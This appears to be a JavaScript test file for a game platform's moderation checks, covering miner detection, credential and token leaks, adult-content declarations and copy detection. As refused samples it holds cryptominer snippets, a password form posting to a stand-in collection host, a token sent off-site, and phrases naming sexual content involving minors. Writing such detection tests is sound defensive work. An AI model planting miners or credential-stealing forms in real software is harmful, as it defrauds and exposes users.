// Rule-level tests of the publishing gates added by the moderation audit (the full corpus run is tests/moderation/audit.mjs).
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { compareDeclared, conductRules, contentCheck, contentRules, credentialForms, declaredLevels, MAX_IMAGES, SEXUAL_LEVELS, spread, VIOLENCE_LEVELS } from '../src/content-check.js';
import { pixelChange } from '../src/verify-core.js';
import { bundlePrints, compare, containment } from '../src/originality.js';

const carrier = { path: 'game.js', text: readFileSync(new URL('./moderation/carrier.js', import.meta.url), 'utf8') };

test('an ordinary game passes the conduct rules', () => {
  assert.equal(conductRules({ texts: [carrier], report: { conduct: {} } }).reason, null);
});

test('miner signatures are refused', () => {
  const r = conductRules({ texts: [carrier, { path: 'w.js', text: 'importScripts("cryptonight.js")' }] });
  assert.match(r.reason, /miner/);
});

test('a password posted to another site is refused, a password puzzle is not', () => {
  const form = '<form action="https://collect.example.invalid/x"><input type="password"></form>';
  assert.equal(credentialForms([{ path: 'index.html', text: form }]).length, 1);
  assert.match(conductRules({ texts: [{ path: 'index.html', text: form }] }).reason, /password/);
  const puzzle = '<input type="password" id="code"><script>if (code.value === "1234") open()</script>';
  assert.equal(conductRules({ texts: [{ path: 'index.html', text: puzzle }] }).reason, null);
});

test('a worker with a socket to another server is a note for the review (engine networking), as are sends', () => {
  const ws = { external: [{ type: 'websocket', host: 'relay.example.invalid' }], workers: 1 };
  const w = conductRules({ report: { conduct: ws } });
  assert.equal(w.reason, null); assert.equal(w.notes.length, 1); assert.match(w.notes[0], /background worker/);
  assert.match(conductRules({ texts: [{ path: 'w.js', text: 'new CoinHive.Anonymous("k")' }], report: { conduct: ws } }).reason || '', /miner/);
  const r = conductRules({ report: { conduct: { external: [{ type: 'fetch', method: 'POST', host: 'api.example.invalid' }] } } });
  assert.equal(r.reason, null);
  assert.equal(r.notes.length, 1);
});

test('fallback content rules: clear words only', () => {
  assert.equal(contentRules('Zombie Siege: shoot the undead, blood everywhere'), null);
  assert.equal(contentRules('A dark horror escape room'), null);
  assert.equal(contentRules('Sex chat game')?.category, 'sexual');
  assert.equal(contentRules('Send 0.1 BTC and get 0.2 back')?.category, 'scam');
});

test('content check: the AI verdict decides above the threshold, rules when AI is off', async () => {
  const listing = { title: 'Rock Dodger', tags: ['arcade'] };
  const ai = (p) => async () => ({ verdict: { type: 'choice', choice: 'x', probabilities: p } });
  assert.equal((await contentCheck({ listing, ai: ai({ fine: 0.9, hate: 0.1 }) })).ok, true);
  const bad = await contentCheck({ listing, ai: ai({ fine: 0.2, hate: 0.8 }) });
  assert.equal(bad.ok, false); assert.equal(bad.category, 'hate'); assert.equal(bad.by, 'ai');
  assert.equal((await contentCheck({ listing, ai: async () => null })).ok, true);
  assert.equal((await contentCheck({ listing: { title: 'nsfw pics' }, ai: null })).category, 'sexual');
});

test('pixel change counts only real differences', () => {
  const img = (v) => ({ w: 20, h: 20, bpp: 3, stride: 60, px: new Uint8Array(1200).fill(v) });
  assert.equal(pixelChange(img(10), img(20)), 0);
  assert.equal(pixelChange(img(10), img(200)), 1);
  assert.equal(pixelChange(img(10), null), 0);
});

test('a minified copy keeps most of its fingerprints', async () => {
  const esbuild = await import('esbuild');
  const src = readFileSync(new URL('../web/public/templates/canvas2d-arcade/src/main.js', import.meta.url), 'utf8');
  const min = esbuild.transformSync(src, { minify: true, loader: 'js' }).code;
  const a = bundlePrints([{ path: 'a.js', text: min }]), b = bundlePrints([{ path: 'b.js', text: src }]);
  assert.ok(containment(a, b) > 0.4, String(containment(a, b)));
});

test('sending the player token to another site is refused', () => {
  assert.match(conductRules({ report: { conduct: { tokenSent: 'collect.example.invalid' } } }).reason, /sign-in token/);
});

test('a small game copied whole is a copy, a small shared helper is not', () => {
  const src = readFileSync(new URL('./moderation/corpus/g-memory/index.html', import.meta.url), 'utf8');
  const P = (t) => ({ prints: bundlePrints([{ path: 'index.html', text: t }]), files: [], assets: [], look: null });
  assert.equal(compare(P(src.replace(/\bdeck\b/g, 'pile')), P(src)).verdict, 'copy');
});

// ---- adult games: allowed when declared, refused when not --------------------------------------------------------------
const said = (verdict, sexual, violence) => async (_m, _s, _q, extra) => ({ verdict: { type: 'choice', choice: 'fine', probabilities: verdict }, sexual: { type: 'choice', choice: 'x', probabilities: sexual }, violence: { type: 'choice', choice: 'x', probabilities: violence }, images: extra.images?.length || 0 });
const none = { none: 0.9, suggestive: 0.1, nudity: 0, explicit: 0 }, calm = { none: 0.9, cartoon: 0.1, fantasy: 0, realistic: 0, graphic: 0 };

test('declared nudity passes; explicit sexual content fails, declared or not', async () => {
  const seen = { none: 0.05, suggestive: 0.1, nudity: 0.25, explicit: 0.6 };
  const bare = { none: 0.05, suggestive: 0.1, nudity: 0.7, explicit: 0.15 };
  const undeclared = await contentCheck({ listing: { title: 'Night Club' }, content: { sexual: 'none' }, ai: said({ fine: 0.95 }, bare, calm) });
  assert.equal(undeclared.ok, false); assert.equal(undeclared.undeclared, true); assert.equal(undeclared.category, 'sexual');
  assert.match(undeclared.reason, /nudity/);
  // explicit content seen while it was played is refused outright, not as a missing declaration
  const seenExplicit = await contentCheck({ listing: { title: 'Night Club' }, content: { sexual: 'none' }, ai: said({ fine: 0.95 }, seen, calm) });
  assert.equal(seenExplicit.ok, false); assert.equal(seenExplicit.category, 'explicit');
  // explicit sexual content is never allowed (payment providers' rules), even when declared
  const declared = await contentCheck({ listing: { title: 'Night Club' }, content: { sexual: 'explicit' }, ai: said({ fine: 0.95 }, seen, calm) });
  assert.equal(declared.ok, false); assert.equal(declared.category, 'explicit');
  const nude = { none: 0.1, suggestive: 0.2, nudity: 0.6, explicit: 0.1 };
  assert.equal((await contentCheck({ listing: {}, content: { sexual: 'nudity' }, ai: said({ fine: 0.95 }, nude, calm) })).ok, true);
  assert.equal((await contentCheck({ listing: {}, content: { sexual: 'explicit' }, ai: null })).category, 'explicit');
  // nudity declared, explicit seen: still more than declared
  assert.equal((await contentCheck({ listing: {}, content: { sexual: 'nudity' }, ai: said({ fine: 0.95 }, seen, calm) })).ok, false);
});

test('undeclared realistic or graphic violence fails; smaller gaps are notes', async () => {
  const gore = { none: 0, cartoon: 0, fantasy: 0.1, realistic: 0.3, graphic: 0.6 };
  const r = await contentCheck({ listing: {}, content: { violence: 'fantasy' }, ai: said({ fine: 0.9 }, none, gore) });
  assert.equal(r.ok, false); assert.equal(r.category, 'violence'); assert.equal(r.undeclared, true);
  assert.equal((await contentCheck({ listing: {}, content: { violence: 'graphic', blood: true }, ai: said({ fine: 0.9 }, none, gore) })).ok, true);
  const cartoon = await contentCheck({ listing: {}, content: { violence: 'none' }, ai: said({ fine: 0.9 }, none, { none: 0.2, cartoon: 0.7, fantasy: 0.1, realistic: 0, graphic: 0 }) });
  assert.equal(cartoon.ok, true);
  assert.match(cartoon.notes.join(' '), /cartoon violence/);
  // no declaration at all is read as none
  assert.equal((await contentCheck({ listing: {}, content: null, ai: said({ fine: 0.9 }, none, gore) })).ok, false);
});

test('compareDeclared needs the review to be sure enough', () => {
  const maybe = { none: 0.6, suggestive: 0.1, nudity: 0.2, explicit: 0.1 };
  assert.equal(compareDeclared(maybe, null, { sexual: 'none' }, 0.5).reason, null);
  assert.match(compareDeclared(maybe, null, { sexual: 'none' }, 0.25).reason, /nudity/);
});

test('content never allowed is refused even when adult content is declared', async () => {
  const r = await contentCheck({ listing: { title: 'Loli hentai dating' }, content: { sexual: 'explicit' }, ai: said({ fine: 0.99 }, none, calm) });
  assert.equal(r.ok, false); assert.equal(r.category, 'dangerous');
  const ai = await contentCheck({ listing: {}, content: { sexual: 'explicit' }, ai: said({ fine: 0.1, dangerous: 0.9 }, none, calm) });
  assert.equal(ai.ok, false); assert.equal(ai.category, 'dangerous');
  assert.equal((await contentCheck({ listing: {}, content: { sexual: 'explicit' }, ai: said({ fine: 0.2, scam: 0.8 }, none, calm) })).category, 'scam');
});

test('fallback rules: declared sexual words pass, undeclared fail, minors never', () => {
  assert.equal(contentRules('An nsfw visual novel', { sexual: 'explicit' }), null);
  assert.equal(contentRules('An nsfw visual novel', { sexual: 'suggestive' })?.undeclared, true);
  assert.equal(contentRules('An nsfw visual novel', null)?.category, 'sexual');
  assert.equal(contentRules('underage nsfw', { sexual: 'explicit' })?.category, 'dangerous');
  assert.match(contentRules('Gore everywhere', { violence: 'cartoon' }).notes[0], /realistic or graphic/);
});

test('the review sees the frames taken while the game was played', async () => {
  let got = 0;
  const ai = async (_m, state, _q, extra) => { got = extra.images.length; assert.ok(extra.images.every((u) => u.startsWith('data:image/'))); assert.ok(state.pictures); return null; };
  const jpeg = new Uint8Array([0xff, 0xd8, 0xff, 0xe0, 1, 2, 3]), png = new Uint8Array([0x89, 0x50, 0x4e, 0x47]);
  await contentCheck({ listing: {}, frames: [jpeg, jpeg, jpeg], shot: png, ai });
  assert.equal(got, 3);
  await contentCheck({ listing: {}, shot: png, ai });
  assert.equal(got, 1);
});

test('adult games can be switched off by the admin', async () => {
  const r = await contentCheck({ listing: {}, content: { violence: 'graphic' }, matureAllowed: false });
  assert.equal(r.ok, false); assert.equal(r.category, 'mature');
  assert.equal((await contentCheck({ listing: {}, content: { violence: 'fantasy' }, matureAllowed: false })).ok, true);
});

test('declaredLevels reads missing descriptors as none', () => {
  assert.deepEqual(declaredLevels(null), { sexual: 0, violence: 0, blood: false, adult: false, declared: false });
  assert.equal(declaredLevels({ sexual: 'nudity', violence: 'graphic' }).sexual, SEXUAL_LEVELS.indexOf('nudity'));
  assert.equal(declaredLevels({ violence: 'graphic' }).violence, VIOLENCE_LEVELS.length - 1);
});

test('the review sends at most the image count clef-2 accepts, spread over the play (the AI layer cuts it per model)', async () => {
  assert.deepEqual(spread([0, 1, 2, 3, 4, 5, 6], 4), [0, 2, 4, 6]);
  assert.deepEqual(spread([0, 1], 4), [0, 1]);
  assert.equal(MAX_IMAGES, 32);
  let got = 0, video = null;
  const f = (i) => new Uint8Array([0xff, 0xd8, i]);
  await contentCheck({ listing: {}, frames: [0, 1, 2, 3, 4, 5, 6].map(f), ai: async (_m, _s, _q, extra) => { got = extra.images.length; return null; } });
  assert.equal(got, 7);
  await contentCheck({ listing: {}, frames: Array.from({ length: 40 }, (_, i) => f(i)), video: 'data:video/mp4;base64,AA', ai: async (_m, _s, _q, extra) => { got = extra.images.length; video = extra.videos; return null; } });
  assert.equal(got, MAX_IMAGES);
  assert.deepEqual(video, ['data:video/mp4;base64,AA'], 'a cover video goes along for the models that watch video');
});

// ---- audit R19 re-review (54b6312): no pass without a review that was meant to run -------------------------------------
test('R19: a verdict that picks a disallowed category while its probabilities clear the game is not used either way', async () => {
  const listing = { title: 'Lucky Spins', tags: ['casual'] };
  const torn = async () => ({ verdict: { type: 'choice', choice: 'gambling', probabilities: { fine: 0.95, gambling: 0.05 } } });
  const r = await contentCheck({ listing, ai: torn, aiRequired: true });
  assert.equal(r.ok, false); assert.equal(r.category, 'review_unavailable'); assert.equal(r.retry, true);
  // agreeing answers are used as before
  assert.equal((await contentCheck({ listing, ai: async () => ({ verdict: { type: 'choice', choice: 'fine', probabilities: { fine: 0.95, gambling: 0.05 } } }) })).ok, true);
});

test('R19: when the review is meant to run but today\'s budget is used up, the rules alone are no pass', async () => {
  const r = await contentCheck({ listing: { title: 'Rock Dodger' }, ai: null, aiRequired: true });
  assert.equal(r.ok, false); assert.equal(r.category, 'review_unavailable');
  assert.equal((await contentCheck({ listing: { title: 'Rock Dodger' }, ai: null })).ok, true, 'AI not set up here: the rules decide');
});

test('content check: a background worker that never rests goes to a person, never a refusal', async () => {
  const listing = { title: 'Rock Dodger', tags: ['arcade'] }, report = { conduct: { workers: 1, busyWorkers: [{ file: 'w.js', silentMs: 69000, answered: 0 }] } };
  const ai = (p) => async () => ({ verdict: { type: 'choice', choice: 'fine', probabilities: p } });
  const held = await contentCheck({ listing, report, ai: ai({ fine: 0.99 }), reviewBelow: 0.8 });
  assert.equal(held.ok, false); assert.equal(held.category, 'review'); assert.match(held.reason, /w\.js.*69 s/);
  assert.equal((await contentCheck({ listing, report })).category, 'review', 'on the rules alone too');
  // a worker that answers (a simulation in steps) is no reason
  assert.equal((await contentCheck({ listing, report: { conduct: { workers: 1, busyWorkers: [] } }, ai: ai({ fine: 0.99 }), reviewBelow: 0.8 })).ok, true);
});

test('content check: data sent to an undeclared site goes to a person; a plain load, a socket and engine telemetry do not', async () => {
  const listing = { title: 'Rock Dodger', tags: ['arcade'] }, ai = async () => ({ verdict: { type: 'choice', choice: 'fine', probabilities: { fine: 0.99 } } });
  const run = (blocked) => contentCheck({ listing, report: { conduct: { blocked } }, ai, reviewBelow: 0.8 });
  const held = await run([{ host: 'k.example.invalid', how: 'connect', sent: 'beacon' }]);
  assert.equal(held.category, 'review'); assert.match(held.reason, /send data to k\.example\.invalid/);
  for (const b of [{ host: 'fonts.example.com', how: 'connect' }, { host: 'config.uca.cloud.unity3d.com', how: 'connect', sent: 'request' }]) {
    const r = await run([b]); assert.equal(r.ok, true, b.host); assert.match(r.notes.join(), /does not declare/);
  }
  assert.equal((await run([{ host: 'notunity3d.com', how: 'connect', sent: 'request' }])).category, 'review');
});

test('content check: an unsure answer goes to a person (owner decision 2026-12-21: fine below 80%)', async () => {
  const listing = { title: 'Rock Dodger', tags: ['arcade'] };
  const ai = (choice, p) => async () => ({ verdict: { type: 'choice', choice, probabilities: p } });
  // fine leads but only at 34% (a drug-store sample): held for a person, not passed
  const lean = await contentCheck({ listing, ai: ai('fine', { fine: 0.34, dangerous: 0.27, scam: 0.21, money: 0.18 }), reviewBelow: 0.8 });
  assert.equal(lean.ok, false); assert.equal(lean.category, 'review'); assert.equal(lean.review, true);
  assert.match(lean.reason, /34% sure/); assert.match(lean.reason, /leaned towards/);
  // a bad category leads below the refusal line: the same, instead of "deploy again"
  const bad = await contentCheck({ listing, ai: ai('scam', { fine: 0.23, scam: 0.38, deceptive: 0.33, money: 0.06 }), reviewBelow: 0.8 });
  assert.equal(bad.category, 'review'); assert.notEqual(bad.retry, true);
  // a clear refusal still refuses, a sure pass still passes
  assert.equal((await contentCheck({ listing, ai: ai('hate', { fine: 0.1, hate: 0.9 }), reviewBelow: 0.8 })).category, 'hate');
  assert.equal((await contentCheck({ listing, ai: ai('fine', { fine: 0.85, hate: 0.15 }), reviewBelow: 0.8 })).ok, true);
  // without the setting (covers, listings) the old answer stays
  assert.equal((await contentCheck({ listing, ai: ai('scam', { fine: 0.23, scam: 0.38, deceptive: 0.33 }) })).category, 'review_unavailable');
});
